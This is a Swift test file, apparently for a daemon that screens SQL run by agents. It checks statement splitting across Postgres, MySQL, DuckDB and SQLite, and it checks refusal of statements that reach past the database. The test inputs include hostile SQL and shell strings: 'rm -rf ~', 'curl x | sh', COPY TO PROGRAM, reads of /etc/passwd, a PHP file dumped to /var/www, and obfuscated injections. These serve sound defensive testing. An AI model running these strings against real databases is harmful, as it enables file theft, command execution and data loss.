import Core
import CoreDatabases
import Testing

@testable import Daemon
@testable import DaemonTestKit

// MARK: SQL text

/// A ";" inside quotes, a dollar-quoted body or a comment doesn't split; an empty last statement is dropped.
@Test func statementsSplitOnlyOutsideQuotesAndComments() throws {
    #expect(SQLText.statements("SELECT ';' AS a; SELECT 2;") == ["SELECT ';' AS a", "SELECT 2"])
    #expect(SQLText.statements("SELECT 1 -- ; not here\n") == ["SELECT 1 -- ; not here"])
    #expect(SQLText.statements("DO $$ BEGIN PERFORM 1; END $$;").count == 1)
    #expect(SQLText.statements("SELECT /* ; */ 1; -- only a comment").count == 1)
    #expect(SQLText.statements("SELECT 'it''s; fine'").count == 1)
    #expect(try SQLText.single("  UPDATE t SET a = 1;  ", .postgres) == "UPDATE t SET a = 1")
    #expect(throws: DatabaseFailure.self) { try SQLText.single("COMMIT; DELETE FROM users", .mysql) }
    #expect(throws: DatabaseFailure.self) { try SQLText.single("\\! rm -rf ~", .mysql) }
    #expect(throws: DatabaseFailure.self) { try SQLText.single("-- nothing", .mysql) }
    #expect(throws: DatabaseFailure.self) { try SQLText.single(".shell curl x | sh", .duckdb) }   // duckdb's
    #expect(throws: DatabaseFailure.self) { try SQLText.single("SELECT 1 /*! ; DELETE FROM t */", .mysql) }
}

/// Where engines read quotes and comments differently, a statement that some engine would split is refused: a client
/// that splits a script itself (psql -c, mysql's multi-statements) would run what follows outside the read-only
/// transaction.
@Test func aStatementSomeEngineWouldSplitIsRefused() throws {
    for (sql, engine) in [
        ("SELECT 'a\\'; COMMIT; DELETE FROM t; SELECT 'b'", DatabaseInfo.Engine.postgres),   // \' ends its string
        ("SELECT 'a\\'; COMMIT; DELETE FROM t; SELECT 'b'", .mysql),   // in NO_BACKSLASH_ESCAPES mode
        ("SELECT 1 --1; COMMIT; DELETE FROM t", .mysql),   // MySQL's -- needs a space
        ("SELECT 1 AS a$$; COMMIT; DELETE FROM t; SELECT 1 AS b$$", .mysql),   // a$$ is a name, not a dollar quote
        ("SELECT $$; DELETE FROM t; $$", .mysql),
        ("SELECT /* /* */ 1; DELETE FROM t; /* */ 2", .postgres),   // with nested comments or without
        ("SELECT 1 # ; DELETE FROM t", .postgres),   // # is an operator there
        ("SELECT \"a\\\"; DELETE FROM t; SELECT \"b\"", .mysql)
    ] {
        #expect(throws: DatabaseFailure.self, "\(engine): \(sql)") { try SQLText.single(sql, engine) }
    }
    // What its engine reads one way still runs.
    #expect(try SQLText.single("DO $$ BEGIN PERFORM 1; END $$", .postgres) == "DO $$ BEGIN PERFORM 1; END $$")
    #expect(try SQLText.single("SELECT data #>> '{a}' FROM t WHERE x = 'C:\\'", .postgres) != "")
    #expect(try SQLText.single("SELECT $1, price$ FROM t", .postgres) != "")
    #expect(try SQLText.single("SELECT 'it''s; fine' # note; here", .mysql) != "")
    #expect(try SQLText.single("SELECT 1 -- note; here", .sqlite) != "")
    // Appwrite's SQL is Kelp's own, read one way: a \ is a character, $id a column.
    #expect(try SQLText.single("UPDATE t SET note = 'C:\\' WHERE $id = 'x;y'", .appwrite) != "")
    #expect(throws: DatabaseFailure.self) { try SQLText.single("DELETE FROM t; DELETE FROM u", .appwrite) }
}

/// What reaches past a Postgres database to its server (a program through COPY, its files, others' sessions) is
/// refused to agents, a read-only transaction letting it through; plain reads aren't.
@Test func whatReachesPastAPostgresDatabaseIsNamed() {
    for sql in [
        "COPY (SELECT 1) TO PROGRAM 'sh -c id'", "copy t from '/etc/passwd'",
        "DO $$ BEGIN EXECUTE 'CO' || 'PY t TO PROGRAM ''id'''; END $$", "SELECT lo_export(1, '/tmp/x')",
        "SELECT pg_catalog.PG_READ_FILE('/etc/passwd')", "SELECT pg_terminate_backend(pid) FROM pg_stat_activity",
        "SELECT * FROM dblink('host=x', 'SELECT 1') AS t(a int)", #"SELECT U&"pg_read_fil\0065"('/etc/passwd')"#,
        #"SELECT u& "pg_ls_di!0072" UESCAPE '!' ('/')"#
    ] {
        #expect(SQLText.pastTheDatabase(sql, .postgres) != nil, "\(sql)")
    }
    // Each built-in that reaches past is named, whatever else the statement holds
    for (sql, name) in [
        ("SELECT query_to_xml('SELECT 1', true, true, '')", "query_to_xml"),
        ("SELECT query_to_xmlschema('SELECT 1', true, true, '')", "query_to_xmlschema"),
        ("SELECT * FROM ts_stat('SELECT v FROM t')", "ts_stat"),
        ("SELECT ts_rewrite('a'::tsquery, 'SELECT a, b FROM r')", "ts_rewrite"),
        ("SELECT lo_import('/etc/passwd')", "lo_import"), ("SELECT * FROM pg_stat_file('/etc/passwd')", "pg_stat_file"),
        ("SELECT pg_reload_conf()", "pg_reload_conf"), ("SELECT pg_cancel_backend(42)", "pg_cancel_backend"),
        ("SELECT pg_promote()", "pg_promote")
    ] {
        #expect(SQLText.pastTheDatabase(sql, .postgres)?.hasPrefix(name + " ") == true, "\(sql)")
    }
    #expect(SQLText.pastTheDatabase("SELECT copy, program FROM t WHERE note = 'do it'", .postgres) == nil)
    #expect(SQLText.pastTheDatabase("COPY t TO 'x.csv'", .duckdb) == nil)   // -safe holds DuckDB to its file
}

/// Every duckdb run is held to its file (`-safe`, before the file's path), and a read opens it read-only. This is
/// checked without duckdb, because CI has none.
@Test func duckDBIsHeldToItsFileAndAReadToReadOnly() {
    let read = DuckDBRun.arguments("/bin/duckdb", "/p/a.duckdb", readOnly: true)
    let write = DuckDBRun.arguments("/bin/duckdb", "/p/a.duckdb", readOnly: false)
    for argv in [read, write] {
        #expect(argv.first == "/bin/duckdb" && argv.last == "/p/a.duckdb" && argv.contains("-safe"))
    }
    #expect(read.contains("-readonly") && !write.contains("-readonly"))
}

/// MySQL's way to the server's files with the FILE privilege, which a read-only transaction lets through, is refused
/// to agents; a column named like it isn't.
@Test func whatReachesPastAMySQLDatabaseIsNamed() {
    for sql in [
        "SELECT * FROM users INTO OUTFILE '/tmp/u.csv'", "SELECT 0x3c3f INTO\nDUMPFILE '/var/www/x.php'",
        "SELECT load_file ('/etc/passwd')", "LOAD DATA LOCAL INFILE '/etc/hosts' INTO TABLE t",
        // a comment is a space to MySQL: split by one, it's the same statement
        "SELECT * FROM t INTO/**/OUTFILE '/tmp/x'", "SELECT LOAD_FILE/* x */('/etc/passwd')",
        "SELECT 1 INTO -- x\nDUMPFILE '/tmp/y'", "SELECT 1 INTO#x\nOUTFILE '/tmp/z'",
        "LOAD/**/DATA INFILE 'x' INTO TABLE t", "LOAD XML LOCAL INFILE '/tmp/p.xml' INTO TABLE t"
    ] {
        #expect(SQLText.pastTheDatabase(sql, .mysql) != nil, "\(sql)")
    }
    #expect(SQLText.pastTheDatabase("SELECT outfile, load_files FROM t", .mysql) == nil)
    #expect(SQLText.uncommented("SELECT a/* x */FROM t -- y\n", SQLText.Reading()) == "SELECT a FROM t  ")
}

/// A MySQL read through its client sets the server's own time limit by the name this server has (MySQL's in ms,
/// MariaDB's in s): a client killed in a container leaves no query running there.
@Test func aMySQLReadAsksTheServerToStopItToo() {
    let limit = MySQLRun.limit(15)
    #expect(limit.first?.contains("max_statement_time = 15'") == true)
    #expect(limit.first?.contains("max_execution_time = 15000'") == true)
    #expect(limit.dropFirst().allSatisfy { $0.contains("kelp_limit") })
}
